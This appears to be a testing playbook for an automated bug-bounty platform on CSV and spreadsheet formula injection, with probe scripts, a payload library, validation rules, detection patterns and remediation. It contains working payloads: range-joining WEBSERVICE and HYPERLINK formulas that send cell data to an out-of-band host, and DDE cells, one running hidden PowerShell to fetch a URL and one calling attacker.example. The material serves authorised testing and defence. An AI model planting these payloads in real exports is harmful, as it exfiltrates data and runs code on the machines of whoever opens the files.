---
name: csv-injection
category: vulnerabilities
aliases: ["csv", "formula_injection", "csv-injection", "cwe-1236"]
description: Formula injection in CSV, TSV, XLSX and spreadsheet exports, from finding the export cell through the evaluation, quoting, outbound-request, cell-exfiltration, DDE, import round-trip and locale probes to the decision tree, validation, false positives, evidence bar and platform execution path.
depends_on: []
---

# CSV Injection

CSV injection is client-side code execution aimed at the person who opens the
export. The server writes a cell; the spreadsheet evaluates it. The bug lives
in the export path, but the impact lands on an analyst workstation, a support
console, a finance team, or an automated importer. It is regularly dismissed as
low severity and regularly pays when the export is an admin or trust-and-safety
surface, or when the value travels through an import and back out again.

Ownership, cited once: this file owns the spreadsheet sink itself, meaning the
formula prefix, the parser that chooses text or formula, the evaluator, and the
evidence that an evaluator ran the cell. The import and upload half is
`insecure-file-uploads`; the stored-value-fires-later primitive, including the
re-export shape, is `second-order`; the sibling class where attacker data
becomes log structure is `log-injection`. If the formula arrives in an uploaded
file rather than a database field, run the import path there and return here
for the evaluator.

## When this applies

Use this file when any of these are true:

- The application exports user-controlled data to CSV, TSV, XLSX, or a
  spreadsheet-compatible format, visible as a control or route such as
  `/export`, `/report`, `/download`, `/csv`, `/xlsx`, `/billing/export` with a
  response type of `text/csv`, `text/tab-separated-values`,
  `application/vnd.ms-excel`, or the XLSX type.
- An admin, support, finance, or analytics console downloads a report.
- A user-supplied name, email, comment, filename, address, ticket subject,
  custom field, or vendor name appears in an export.
- The application imports CSV or spreadsheet files and re-exports them, or an
  import shows the parsed rows back.
- A webhook, ticket, CRM, or BI integration writes attacker data into a sheet.
- An export is generated on a schedule and mailed or dropped for someone else
  to open.

Do not use it on a JSON-only API with no export path and no spreadsheet
consumer: the formula needs an evaluator, and the evaluator needs an opener.

## Mechanism table

| Mechanism | The assumption that breaks | What you observe | First test |
| --- | --- | --- | --- |
| Formula-prefixed cell | A downloaded report is inert data | The cell evaluates on open; `=1+1` shows 2 | Test 1 |
| Quoted CSV field | CSV quoting neutralizes content | The quoted cell still evaluates | Test 2 |
| Leading whitespace or BOM | Importers treat whitespace as text | The importer trims, then checks the prefix | Test 2 |
| Import round trip | The import validator guards the sink | The value is stored, then written back as a formula | Test 6 |
| Stored re-export | The report writer is far from the input | The payload waits in a row and fires in a later export | Test 6, Test 9 |
| Outbound-request formula | A cell cannot make network calls | WEBSERVICE or IMPORT* requests your URL on open | Test 3 |
| Cell-reference exfiltration | Cell data never leaves the sheet | A formula joins a range into a URL | Test 4 |
| DDE field | A formula cannot start a program | cmd or MSEXCEL DDE runs, subject to the prompt | Test 5 |
| XLSX typed cell | The file format is safer than CSV | A cell typed as a formula evaluates | Test 7 |
| BI or CRM importer | Importers store strings only | The tool evaluates, or re-exports downstream | Test 7, Test 9 |
| Automated consumer | A human has to open the file | A bot, scheduler, or importer is the opener | Test 9 |
| Locale and dialect variant | A comma formula is universal | The evaluator expects another separator or type | Test 8 |

## Discovery

Start from recorded traffic instead of guessing route names.

```bash
T="https://target.example"

# Platform: traffic_search host="target.example" contains="export"
# Platform: traffic_search host="target.example" contains="report" limit=10
# Platform: traffic_search host="target.example" body_contains="text/csv"
# Platform: traffic_get id=<traffic id>; traffic_blob hash=<hash> if truncated.

curl -sS -c cookies.txt -b cookies.txt -X POST "$T/api/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"tester@example.test","password":"REDACTED"}'
curl -sS -D headers.txt -b cookies.txt -o export.csv \
  "$T/api/admin/reports/users?format=csv"
grep -iE '^(http/|content-type:|content-disposition:)' headers.txt
```

```python
# Confirm what the route writes without opening it. Stdlib only.
import csv, hashlib, io

data = open("export.csv", "rb").read()
print("bytes", len(data), "sha256", hashlib.sha256(data).hexdigest())
print("first 120 bytes", data[:120])
rows = list(csv.reader(io.StringIO(data.decode("utf-8-sig", "replace"))))
print("rows", len(rows), "width", len(rows[0]) if rows else 0)
for r, row in enumerate(rows[:4]):
    for c, cell in enumerate(row):
        if cell[:1] in "=+-@":
            print("formula-looking cell at", r, c, repr(cell[:60]))
```

If a JavaScript bundle renders the export, run `js_pipeline` on the bundle URL
and search the extracted strings for `csv`, `export`, `report`, or `download`.
If a logged-in browser is required, use `browser_session` actions `navigate`
and `download`, then find the same request with `traffic_search`.

## Probe harness and safe lab

Every test assumes a test account, a test workbook, and an isolated machine.
Never open an untrusted export on a production workstation.

```python
# Lab helpers: write a field, read a CSV, print every formula-looking cell.
import csv, io, json, urllib.request

T = "https://target.example"
CB = "https://oob.example/oob/<32-hex-token>"  # from oob_create; never invent it

def call(path, body, method="PATCH"):
    req = urllib.request.Request(
        T + path, data=json.dumps(body).encode(),
        headers={"Content-Type": "application/json"}, method=method)
    with urllib.request.urlopen(req, timeout=15) as r:
        return r.status, r.read(4000)

def cells(path):
    return list(csv.reader(io.StringIO(
        open(path, "rb").read().decode("utf-8-sig", "replace"))))

def show_formulas(rows, limit=5):
    for r, row in enumerate(rows[:limit]):
        for c, value in enumerate(row):
            if value[:1] in "=+-@":
                print("row", r, "col", c, repr(value[:80]))
```

1. Use a dedicated test account and tenant; `obsidra_test_account` action `plan`
   then `register` when the app needs a login you own.
2. Download the export and inspect the raw bytes before any spreadsheet opens
   it; open it only in an isolated VM with a proxy in front of the spreadsheet.
3. Use `=1+1` before any outbound formula, and keep the OOB collector unique per
   payload so a delayed hit is attributable.
4. Do not send DDE to a real employee. Fire it only in the isolated VM, and
   record the build, locale, and prompt text, or say they were not observed.

## Test 1: Formula evaluation through the export

The first question is not "does it execute code" but "does the file preserve
the leading character, and does an evaluator act on it".

```bash
T="https://target.example"

# Control: a benign value in the same column.
curl -sS -b cookies.txt -X PATCH "$T/api/profile" \
  -H 'Content-Type: application/json' -d '{"display_name":"1plus1"}'
curl -sS -b cookies.txt -o control.csv "$T/api/admin/reports/users?format=csv"

# Payload.
curl -sS -b cookies.txt -X PATCH "$T/api/profile" \
  -H 'Content-Type: application/json' -d '{"display_name":"=1+1"}'
curl -sS -b cookies.txt -o proof.csv "$T/api/admin/reports/users?format=csv"

```

```python
# Same two writes when the field is a description or a ticket subject.
st, _ = call("/api/profile", {"display_name": "=1+1"})
print("write status", st)
show_formulas(cells("proof.csv"))
# In the isolated workbook the cell must show the number 2. A cell that still
# shows the four characters =1+1 is a control; see Test 2.
```

- Unescaped `=1+1` in the raw file and `2` in the workbook: evaluation is
  confirmed for this export.
- `'=1+1`, a leading tab, or a leading space in the raw file: the exporter is
  prefixing. Do not stop; test the round trip and locale variants, and check
  whether a later export drops the prefix.
- Text in the workbook: the evaluator does not trust the file. Shift to the
  import/re-export and automated-consumer shapes.
- Field never reaches this export: try other formats and roles before
  dismissing.

Record the request body, cell offset, file line, and file hash as evidence.

## Test 2: Quoting, whitespace, BOM and prefix bypasses

CSV quoting is not a defense. A field can be quoted and still evaluated; the
formula prefix is the trigger, not the delimiter.

```bash
T="https://target.example"
i=0
for v in '=1+1' "'=1+1" ' =1+1' '+1+1' '-1+1' '@SUM(1,1)'; do
  printf '{"display_name": %s}' \
    "$(python3 -c 'import json,sys; print(json.dumps(sys.argv[1]))' "$v")" > "p-$i.json"
  curl -sS -b cookies.txt -X PATCH "$T/api/profile" \
    -H 'Content-Type: application/json' --data-binary "@p-$i.json"
  curl -sS -b cookies.txt -o "variant-$i.csv" \
    "$T/api/admin/reports/users?format=csv"
  i=$((i+1))
done
```

```python
# The bytes decide, not the UI: print each variant's first data row.
import csv, io

variants = ["=1+1", "'=1+1", " =1+1", "+1+1", "-1+1", "@SUM(1,1)"]
for i, v in enumerate(variants):
    rows = list(csv.reader(io.StringIO(
        open("variant-%d.csv" % i, "rb").read().decode("utf-8-sig", "replace"))))
    print(i, repr(v), "->", [repr(c[:20]) for c in (rows[1][:4] if len(rows) > 1 else [])])
```

- `'=1+1`: Excel shows text; another importer or a later export may drop the
  apostrophe and re-arm the value.
- Leading space or tab: some exporters trim, some importers trim after reading,
  and the trim can land on the wrong side of the check. A tab is also a
  legitimate cell prefix that survives CSV.
- UTF-8 BOM: it may land inside the first cell and change what the parser sees.
  Test a header cell and a data cell separately in the lab.
- A fullwidth equals sign or a lookalike: useful only when the importer or a
  downstream normalizer maps it to `=`. Keep the file ASCII except for that one
  character and pair it with a text control.
- Embedded newline inside a quoted value: a naive parser can produce a second
  row, and that row can start with a formula.

The control is the same export with a benign value in the same column; if it
evaluates too, the cause is a template or a client viewer.

## Test 3: Outbound-request formulas

This is the cleanest proof that a spreadsheet, not the browser, acted. Mint the
collaborator first and put its URL inside the formula.

```bash
# Platform: oob_create purpose="CSV formula outbound fetch" ttl_minutes=30
CB="https://oob.example/oob/0123456789abcdef0123456789abcdef"
T="https://target.example"

python3 - <<'PY'
import json, os
cb = os.environ["CB"]
json.dump({"display_name": '=WEBSERVICE("%s/t3-a")' % cb}, open("p-a.json", "w"))
json.dump({"display_name": '=IMPORTXML("%s/t3-b","//a")' % cb}, open("p-b.json", "w"))
PY
curl -sS -b cookies.txt -X PATCH "$T/api/profile" \
  -H 'Content-Type: application/json' --data-binary @p-a.json
curl -sS -b cookies.txt -X PATCH "$T/api/profile" \
  -H 'Content-Type: application/json' --data-binary @p-b.json
curl -sS -b cookies.txt -o t3-a.csv "$T/api/admin/reports/users?format=csv"
curl -sS -b cookies.txt -o t3-b.csv "$T/api/admin/reports/users?format=csv"

# Platform: oob_hits token=<token> after_id=<highest id> wait_seconds=90
```

```python
# Build each fetcher variant and record what landed in the file.
import json, os
cb = os.environ.get("CB", "https://oob.example/oob/<token>")
for name, fn in (("webservice", '=WEBSERVICE("%s/t3-ws")'),
                 ("importxml", '=IMPORTXML("%s/t3-xml","//a")'),
                 ("importdata", '=IMPORTDATA("%s/t3-data")')):
    print(name, json.dumps({"display_name": fn % cb}))
```

Test the right function for the evaluator:

- Excel on Windows and LibreOffice Calc implement `WEBSERVICE`; Excel for Mac
  does not in every build, and Protected View blocks external functions until
  content is enabled.
- Google Sheets implements `IMPORTXML`, `IMPORTDATA`, `IMPORTHTML`, and
  `IMPORTFEED`; those are Sheets functions, not Excel functions.
- Sheet settings decide whether it fires: sheets text-to-formula, LibreOffice
  recalculation on load, Excel external-content prompts. A blocked function is
  not a clean target: record the exact error (`#NAME?`, `#VALUE!`,
  `#BLOCKED!`) or prompt text, because another evaluator may support it.

A callback with the spreadsheet user-agent and a target-side address proves the
evaluator fetched on open. If nothing arrives, check whether the file was opened
in Protected View or offline, and whether the exporter wrote the column as text,
before concluding the endpoint is safe.

## Test 4: Cell exfiltration

The formula can reference any cell in the exported sheet, so an
attacker-controlled name can pull a neighbouring value or a whole column into a
URL.

```python
import json, os
cb = os.environ.get("CB", "https://oob.example/oob/<token>")
formulas = {
  "one_cell": '=HYPERLINK("%s/t4-cell?d="&D2,"open")' % cb,
  "row_join": '=HYPERLINK("%s/t4-row?d="&C2&D2&E2,"open")' % cb,
  "column_range": '=WEBSERVICE("%s/t4-range?d="&TEXTJOIN("|",TRUE,D2:D200))' % cb,
  "encoded": '=WEBSERVICE("%s/t4-enc?d="&ENCODEURL(TEXTJOIN("|",TRUE,D2:D50)))' % cb,
}
for k, v in formulas.items():
    json.dump({"display_name": v}, open("p-%s.json" % k, "w"))
    print(k, v[:100])
```

```bash
curl -sS -b cookies.txt -X PATCH "$T/api/profile" \
  -H 'Content-Type: application/json' --data-binary @p-one_cell.json
curl -sS -b cookies.txt -o t4.csv "$T/api/admin/reports/users?format=csv"
# Platform: oob_hits token=<token> after_id=<highest id> wait_seconds=90
```

What each shape needs from the victim:

- `HYPERLINK` does not fetch on open in Excel. It is click-triggered: the victim
  clicks the cell and the browser requests your URL with the sheet data
  attached. That is still real proof inside a report someone reads, but the
  click belongs in the evidence.
- `WEBSERVICE` with a range join fetches on open or recalc with no click, the
  strongest variant when the evaluator supports it and external functions are
  allowed: one cell, one request, the whole column.
- URL length limits apply: chunk by column window or row group, each chunk with
  its own path so arrivals are attributable.

The control is the same formula pointing at a public host, or a HYPERLINK with
no cell reference. If both fire, the sheet is evaluating something you did not
inject, or your own browser preview or proxy made the request.

## Test 5: DDE and command formulas, isolated lab only

DDE is the highest-claimed and least reliable shape. It needs an evaluator that
allows DDE, a file opened outside Protected View, and in many builds an explicit
approval of a security notice.

```text
=cmd|' /C calc'!A0
=cmd|' /c powershell -nop -w hidden -c "iwr http://oob.example/dde"'!A0
=MSEXCEL|'\\attacker.example\share\file.xlsx'!A0
=DDE("cmd";"/C calc";"A0")
```

```bash
# Lab only: build the CSV, then open it in the isolated VM, never on a real
# employee session. Record build, policy, and prompt text.
python3 - <<'PY'
import csv
with open("dde-lab.csv", "w", newline="") as f:
    w = csv.writer(f)
    w.writerow(["name", "email"])
    w.writerow(["=cmd|' /C calc'!A0", "tester@example.test"])
print("wrote dde-lab.csv; open only inside the isolated VM")
PY
xxd dde-lab.csv | head -5
```

```python
# Compare prompt behaviour across the builds you have, and stop at the prompt.
import subprocess
try:
    run = subprocess.run(["libreoffice", "--headless", "--convert-to", "csv",
                          "dde-lab.csv"], capture_output=True, text=True, timeout=60)
    print(run.returncode, run.stdout[:300])
except FileNotFoundError:
    print("no local evaluator; use the isolated VM")
```

- The lab VM is the victim; a real employee or customer never is.
- Do not claim silent remote code execution from a DDE cell. Current Excel
  builds show a security prompt and many enterprise policies disable DDE.
  Quote the prompt, build, and policy, or report the Test 3 outbound formula.
- LibreOffice Calc has DDE settings that are off by default in many builds. A
  negative result in Calc says nothing about Excel.
- A prompt is still a social-engineering primitive: the report says the export
  reaches a DDE prompt on the analyst build, not that the export is RCE.

## Test 6: Import round trip and re-export

The highest-value shape: the attacker never touches the victim. A public form
or import writes a formula into a CRM, and an internal export executes it later.
The parser half of the path is `insecure-file-uploads`; this test owns the
re-export evaluator.

```bash
printf 'name,email\n=1+1,tester@example.test\n' > roundtrip.csv
curl -sS -b cookies.txt -F 'file=@roundtrip.csv;type=text/csv' \
  "$T/api/import/contacts"
sleep 2
curl -sS -b cookies.txt -o roundtrip-export.csv "$T/api/contacts.csv"
```

```python
# Does the value survive the round trip with its prefix intact?
import csv, hashlib, io

def head(path, n=3):
    rows = list(csv.reader(io.StringIO(
        open(path, "rb").read().decode("utf-8-sig", "replace"))))
    return rows[:n]

for p in ("roundtrip.csv", "roundtrip-export.csv"):
    print(p, "sha256", hashlib.sha256(open(p, "rb").read()).hexdigest())
    for row in head(p):
        print("   ", [repr(c[:30]) for c in row])
```

- Does the import strip the leading `=`, or store the raw text? Does the export
  add a quote or an apostrophe? A quote is not a fix; the evaluator decides.
- Does a later role-specific export include the field? An import that hides the
  column from the importing UI can still expose it to the admin export.
- Does importing the exported file again re-arm the value? That is the
  second-order shape: each hop loses a little more protection.

Use two identities when the path crosses roles: write low privilege, export as
an admin, so the admin export is a real cross-role test.

## Test 7: XLSX, TSV and BI importers

The file format does not save the target. An XLSX cell can be a formula cell or
a string cell, and the exporter's choice decides.

```bash
curl -sS -b cookies.txt -o users.xlsx "$T/api/admin/reports/users.xlsx"
ls -l users.xlsx && file users.xlsx
curl -sS -b cookies.txt -o users.tsv "$T/api/admin/reports/users.tsv"
awk -F'\t' 'NR<=3 {print NF}' users.tsv; head -3 users.tsv | cut -c1-120
```

```python
# Read the workbook without a spreadsheet library: unzip and inspect the XML.
import re, zipfile

z = zipfile.ZipFile("users.xlsx")
if "xl/sharedStrings.xml" in z.namelist():
    sst = z.read("xl/sharedStrings.xml").decode("utf-8", "replace")
    print("shared strings:", re.findall(r"<t[^>]*>([^<]{0,60})</t>", sst)[:8])
sheet = z.read("xl/worksheets/sheet1.xml").decode("utf-8", "replace")
for c in re.findall(r"<c [^>]*>(?:(?!</c>).){0,160}</c>", sheet)[:6]:
    print(c[:200])
# A formula cell carries <f> inside <c>; a string cell carries <is> or a shared
# string index. Quote the exact <c> element in the evidence.
```

BI and CRM importers are a separate evaluator:

- Some import every value as a string and never evaluate; the finding is then
  only in a later re-export.
- Some connectors infer types and convert a leading `=` into a formula field.
- Some dashboards render the cell in an HTML table, which is a different sink
  owned by `xss` and `second-order`, not by this file.
- A feed consumed by a spreadsheet (a Sheets `IMPORTDATA` against the target's
  CSV URL) puts the evaluator behind the target's own URL. That shape deserves
  a dedicated test: the sheet pulls the CSV, the CSV carries a formula, the
  sheet evaluates it.

State the importer and version. "The tool evaluated the cell" without naming
the tool is not reproducible.

## Test 8: Locale, encoding and dialect variants

A formula that uses commas may be text in a locale that expects semicolons for
arguments, and a semicolon-delimited CSV may still be split on commas by a
naive importer.

```bash
curl -sS -b cookies.txt -H 'Accept-Language: de-DE' \
  -o users-de.csv "$T/api/admin/reports/users?format=csv"

python3 - <<'PY'
import csv
sample = open("users-de.csv", "rb").read()[:4096].decode("utf-8-sig", "replace")
try:
    print("sniffed", repr(csv.Sniffer().sniff(sample).delimiter))
except csv.Error as e:
    print("sniffer failed", e)
print(repr(sample[:200]))
PY
```

```python
# Build the payload for each argument separator and each file dialect.
import csv

cb = "https://oob.example/oob/<token>"
for sep, tag in ((",", "comma"), (";", "semi")):
    formula = '=WEBSERVICE("%s/t8-%s")' % (cb, tag)
    with open("locale-%s.csv" % tag, "w", newline="") as f:
        w = csv.writer(f, delimiter=sep)
        w.writerow(["name", "email"])
        w.writerow([formula, "tester@example.test"])
    print(sep, formula)
```

- UTF-8 BOM: it can be read as part of the first cell; test a header cell and a
  data cell separately.
- CRLF versus LF: a naive splitter can leave `\r` on the cell and change the
  formula tail; escaped quotes (`""`) and quoted separators can make the writer
  and the reader disagree.
- A tab-separated export, or a semicolon argument separator in a comma file, may
  be text or normalized. The negative control tells you which.

## Test 9: Scheduled exports and automated consumers

The victim may be a machine. A scheduled finance export, a BI ingest, or a
mail-processing agent can open or re-serve the file with nobody watching.

```bash
# Platform: traffic_search host="target.example" contains="schedule" limit=10
curl -sS -b cookies.txt "$T/api/admin/reports/schedules" | head -c 2000
```

```python
# Prove the payload is in a generated artifact without opening it, and record
# who the artifact is addressed to.
import csv, glob, io

for path in glob.glob("scheduled-*.csv"):
    rows = list(csv.reader(io.StringIO(
        open(path, "rb").read().decode("utf-8-sig", "replace"))))
    hits = [(r, c, v[:40]) for r, row in enumerate(rows)
            for c, v in enumerate(row) if v[:1] in "=+-@"]
    print(path, "rows", len(rows), "hits", hits[:5])
```

- The export is generated on a timetable and mailed to a group, so the victim
  set is a team and the trigger is time, not a click; the recipient list is in
  the app or a captured response, and addresses are redacted like any personal
  data.
- The automated consumer that re-serves the CSV is a second evaluator: a mail
  robot that opens links, a BI job that re-exports, a support tool that renders
  the row. The stored-value primitive is `second-order`; the sink is still the
  spreadsheet that finally opens the cell.
- If the file is only stored and never opened, there is no evaluator and no
  finding. Record the honest negative.

## Payload library

```text
=1+1
=HYPERLINK("http://oob.example/?"&D2,"click")
=HYPERLINK("http://oob.example/?"&C2&D2&E2,"click")
=WEBSERVICE("http://oob.example/")
=WEBSERVICE("http://oob.example/?"&TEXTJOIN("|",TRUE,D2:D200))
=IMPORTXML("http://oob.example/","//x")
=IMPORTDATA("http://oob.example/data.csv")
=IMPORTHTML("http://oob.example/","table",1)
=IMPORTFEED("http://oob.example/feed")
=cmd|' /C calc'!A0
=MSEXCEL|'\\attacker.example\share\file.xlsx'!A0
=DDE("cmd";"/C calc";"A0")
+1+1
-1+1
@SUM(1,1)
=TEXTJOIN(",",TRUE,A2:E2)
=CHAR(61)&"1+1"
```

Trigger mapping: evaluation formulas and fetchers fire on open, HYPERLINK
needs a click, DDE needs the file open plus the security prompt, and
`CHAR(61)&...` assembles the prefix at evaluation time instead of storing it.

Parser variants to keep in the same workbook: leading whitespace before the
prefix, a quoted field with an embedded newline and a second formula row, a
Unicode lookalike where the importer normalizes, a semicolon argument locale,
and an XLSX cell typed as a formula.

## Deployment matrix

| Stack | Formula behavior | Practical difference |
| --- | --- | --- |
| Excel (Windows) | Formulas and DDE | DDE prompts; WEBSERVICE and HYPERLINK fire when external content is allowed |
| Excel (Mac) | Formulas | DDE differs; WEBSERVICE missing in some builds |
| Google Sheets | Formulas | IMPORT* may be restricted; a setting controls text-to-formula conversion |
| LibreOffice Calc | Formulas | DDE off by default in many builds; recalculation on load prompts |
| CSV viewers, text editors | None | A viewer is not a victim |
| BI tools and CRM import | Parse, store, maybe re-export | Depends on the connector and the inferred type; the second export is often the sink |

## Decision tree

Walk top to bottom and stop at the first branch that answers.

1. **Is there an export, download, or feed that includes a field you control?**
   If no, the class is not here. A field in the UI is not proof it reaches a
   file; find the file.
2. **Does the raw file preserve a leading formula character?** Inspect bytes.
   If the exporter prefixes or quotes, keep the file as a control and test the
   round trip and locale variants before calling it safe.
3. **Does an evaluator act on the cell?** A spreadsheet you control showing 2
   for `=1+1` confirms it; a viewer showing text does not. No evaluator, no
   finding.
4. **Who or what opens the file?** Analyst, admin, scheduled job, BI ingest, or
   mail robot: the opener is the victim class and sets the ceiling.
5. **Which formula reaches the strongest honest impact?** Open-triggered
   WEBSERVICE with a range join beats click-triggered HYPERLINK beats a bare
   evaluation; DDE only with a demonstrated prompt and policy.
6. **Is there an import or re-export hop?** If yes, write low privilege, export
   as a role with sensitive columns, and prove the value survived each hop.
7. **Is the callback attributable to the spreadsheet?** Check user-agent and
   source address; a hit from your own preview is not the finding.
8. **Does the program pay client-side or social-engineering findings?** If the
   victim must click or enable content, quote the policy and frame accordingly;
   `program_intel` `action="detail"` carries submission state and scope, not
   the policy prose.

The order is fixed: export, byte preservation, evaluation, victim, impact.

## Validation

1. Prove the exact field and request that carries the payload: method, path,
   parameter, body, and the account that set it.
2. Show the raw exported bytes with the unescaped cell, the cell offset, the
   file hash, and the content type. A quote is not a fix.
3. Show a control: benign value in the same column opens as text, payload value
   opens as a formula.
4. Show evaluation on a spreadsheet you control, or a callback from the
   spreadsheet with its user-agent and source address; for a click-triggered
   formula, show the click and the arriving request.
5. Name the victim: role, columns, and whether the export is scheduled or
   cross-role. Prove reproducibility with a second export that carries the same
   value and repeats the evaluation or callback.
6. For DDE, name the evaluator build, the prompt text, and the policy; without
   that, downgrade to the outbound-request finding.

## False positives

- **The cell is text.** Apostrophe prefix, tab, explicit string type, or a
  spreadsheet setting turned the formula into text. The control shows the same.
- **The importer disables formulas.** A BI tool or viewer never evaluates.
  Check the tool, not only the file.
- **The opener is a web preview.** The request may come from the application
  server or your browser, not the spreadsheet. Compare user-agent and address.
- **A formula in a static template.** Written by the exporter with no
  user-controlled input, it is not injection.
- **The victim never opens it.** An export nobody downloads and no job opens has
  no evaluator; a viewer or text editor is not Excel, so the bytes are not the
  finding and the evaluation is.
- **The user must enable content or approve a prompt.** That is social
  engineering, and some programs exclude it. Read the policy before calling DDE
  code execution.
- **Locale separators or dialect mismatch made it text.** A comma formula in a
  semicolon locale may be stored as a string, and a tab-separated export quotes
  and escapes differently; the importer may never produce a formula cell.
- **The callback is your own.** Your browser preloads the URL, or the reviewing
  proxy visits it. A spreadsheet fetch has a distinct shape.
- **The formula lands in a column re-serialized as JSON or HTML.** The
  spreadsheet is not the consumer; that sink belongs to `second-order` or `xss`.

## Chain to impact

- **CSV injection to analyst workstation.** A support agent opens a ticket
  export whose requester name is a range-joining `WEBSERVICE` formula; the
  spreadsheet fetches on open and the URL carries the rows the agent can see.
  The highest shape without DDE.
- **CSV injection to DDE to code execution.** Only with a demonstrated build,
  prompt, and policy. Where the program pays social engineering the prompt is
  the finding; where it does not, report the outbound-request formula.
- **CSV injection to credential phishing.** A HYPERLINK cell points at a
  lookalike login; the click is the precondition and the cell can carry the
  analyst's email so the page is pre-addressed.
- **Import to re-export.** A public form writes a formula into a CRM; the
  internal finance export executes it. The attacker never touches the victim.
  The primitive is `second-order`; the evaluator is here.
- **Scheduled export or automated consumer.** A nightly report mails a CSV, or a
  mail-processing agent or RPA bot opens it. The victim set is a team or a
  machine, time is the trigger, and no click or phishing precondition exists.

The ceiling: this class reaches the client that opens the file, not the server.
Do not claim server RCE from a spreadsheet cell. Severity is set by who opens
the export and what the sheet contains; an admin export with sensitive columns
differs from a public report with none.

## Evidence bar

| Artefact | What it must show | Source |
| --- | --- | --- |
| Field write | Method, path, parameter, body, account, timestamp | `traffic_search`, `traffic_get` |
| Export response | Route, role, format, type, filename | `traffic_get` headers |
| Raw file | Cell bytes, offset, line, sha256, size | Local file, `traffic_blob` |
| Evaluation | `=1+1` shows 2, or the spreadsheet's outbound request | Workbook read, `oob_hits` |
| Control | Benign value in the same column opens as text | Paired export and workbook |
| Victim | Role, columns, schedule, recipient group | Application plus `program_intel` |
| DDE | Evaluator build, prompt text, policy | Isolated lab notes |
| Persistence | Second export carries the same value | Two export hashes |

A finding needs the field write, the raw file, the evaluation or callback, and
the victim. A bare `=1+1` with no victim and no consequence is informational.
Store baseline and proof traffic with roles `baseline` and `proof`; the
benign-value export is `verification`. Do not attach a live malicious workbook; a text CSV, the exact cell bytes, and
a callback log are enough.

## Platform execution path

1. `chain-building` with `vulnclass="csv-injection"` for the class skeleton
   and proof bar; `text` when the name does not resolve.
2. `program_intel` `action="list"` then `action="detail"` with `platform` and
   `handle` to confirm the export host is in scope, the class is payable, and
   analyst-targeted findings are not excluded; `action="scope"` when the export
   lives on a second host.
3. `traffic_search` `host` with `contains="export"`, `contains="report"`,
   `contains="download"`, or `body_contains="text/csv"` for the export request
   and headers; `traffic_get` `id`; `traffic_blob` `hash` when truncated. If
   the export was not captured, do not guess the route from the UI alone.
4. `obsidra_test_account` `action="plan"` with `host` or `signup_url`; `action=
   "register"` `max_accounts=2` for a writer and an admin-side exporter;
   `action="list"` `reveal=true` only for replay; `action="email_check"` when
   the app verifies the address; `action="delete"` at the end.
5. `oob_create` with `purpose` and a short `ttl_minutes`; check `configured`
   before building a formula that needs a public URL. `oob_hits` with `token`,
   `after_id`, `wait_seconds`, quoting `remote_addr`, `user_agent`, and path.
6. `browser_session` actions `open` and `navigate` with `lease_id` when the
   export needs a logged-in browser or the evaluator is a web spreadsheet;
   `download` for the artifact; `screenshot` when the evaluation is only
   visible on screen; `har` for the transcript.
7. `js_pipeline` on the bundle URL when the export route or the viewer is
   client-side; search the extracted strings for the export path and filename.
8. `insert_assets` one endpoint asset for the export route with `url`,
   upper-case `method`, and `params` `{location,name,value,type}`; one `service`
   asset for the spreadsheet or importer family you proved.
9. `record_fact` once per verdict: `summary` the classification, `detail` the
   field, raw cell, evaluator and victim, `evidence` one line, `confidence`
   `observed` or `inferred`; put the negative in `facts[]` when the exporter
   escapes the prefix.
10. `report_finding` with `vulnclass="csv-injection"`, `name` class plus export
    endpoint (96 characters), `severity`, `summary`, `evidence`, `description`
    root cause, `impact` who opens what, `remediation`, `asset_ids`,
    `intent_id`, and `traffic_refs` with roles `baseline` and `proof`;
    `bind_finding_traffic` with `finding_id` and verified refs, then
    `get_finding_traffic` and `update_finding_report` with the
    `evidence_version` you read. `list_findings` first for duplicates;
    `set_finding_triage` for the victim model; `honeypot_check` on a planted
    host; escalate only on observed impact.

## Safety, stop rules, and checklist

- One evaluation proof and one callback are enough; do not spray DDE at staff
  or mass-mail a poisoned export.
- Never open an untrusted export on a production workstation; the isolated VM is
  part of the apparatus.
- Do not exfiltrate real user data. One row of test data proves the range join;
  a file of customer rows is a second incident.
- A scheduled export with real recipients is a production artifact. Prove the
  formula is in the generated file without opening it on a live machine, and
  report the recipient model rather than triggering a delivery.
- If the program forbids social engineering or client-side findings, report the
  unescaped cell and say plainly that the client-side consequence was not
  exercised.
- Record the negative when an export escapes correctly; it is a valid fact.
- To close a run: export captured, control and payload bytes hashed,
  evaluation proven in the lab, one callback with a spreadsheet user-agent, the
  victim named, the fact recorded, and the report filed with baseline and proof
  traffic.

## Detection engineering

- A CSV cell starting with `=`, `+`, `-`, or `@` in an exported file, or a
  formula in a column that should be text: name, email, subject, comment.
- A CSV export with no escaping of the first character of a user value.
- A callback from a spreadsheet user-agent to an unknown host, or a report
  download by an unusual role.
- A user value that gains a prefix character between store and export, the
  second-order marker.

```text
cell =~ /^[=+\-@]/ && cell not in allowlist
user_agent =~ /(Excel|LibreOffice|Google Sheets|WPS)/ && host = oob
```

## Remediation

- Prefix every user-controlled cell with an apostrophe in the exporter, not in
  the template and not in the database.
- Escape `=`, `+`, `-`, and `@` at the start of a value, including after
  leading whitespace.
- For XLSX, set the cell type to string explicitly so the workbook cannot
  reinterpret the value.
- Warn the user before opening an export that contains external links.
- Add a regression test with `=1+1` and `=HYPERLINK(...)`: build the export,
  open it in a headless spreadsheet, assert the cell is text.
- A content-security-policy header on the download does nothing; the file is
  local after it is saved.
- Fix the import side too: validate the leading character on the way in and
  re-encode on the way out; a one-sided fix loses to a round trip.

## Corpus basis

The corpus has no direct spreadsheet or CSV record. That is a coverage fact,
not a reason to invent one; the mechanism is transferred from records that
establish the same primitives elsewhere, and each row names what transfers.

| Id | What it establishes here |
| --- | --- |
| `synack-020` | A filter at one parse site does not protect a second parse site. The import validator and the re-export writer are different sites; the re-export is where the payload becomes impact. |
| `synack-068` | A display value nobody threat-modelled was still an input, and the import/export feature made it cross-user. Basis of testing boring fields and the round trip. |
| `synack-055` | Enumerate the renderers of an injection, each with its own answer to what the content can cause. Basis of the deployment matrix and naming the evaluator. |
| `synack-057` | A structured field validated by a server-side regex can still carry free text in a sub-syntax. Basis of testing name, email, and subject cells. |
| `synack-007` | A stored value becomes a finding when a renderer consumes it, and the safe proof is the smallest observable effect. Basis of `=1+1` before DDE. |
| `given-017` | An automated consumer of attacker input is a victim class with no click in the loop. Basis of the scheduled-export and automated-importer shapes. |
| `vendor-026` | Refusing a client-side class is a bet on validation cost; a falsifiable reason is required to close it. Basis of the evidence bar. |

## Boundary and handoff

| Question | Owner |
| --- | --- |
| How a file is accepted, parsed, stored, unpacked, or expanded | `insecure-file-uploads` |
| A stored value that fires in a later consumer, re-export, or renderer | `second-order` |
| Attacker data that becomes log structure instead of log data | `log-injection` |
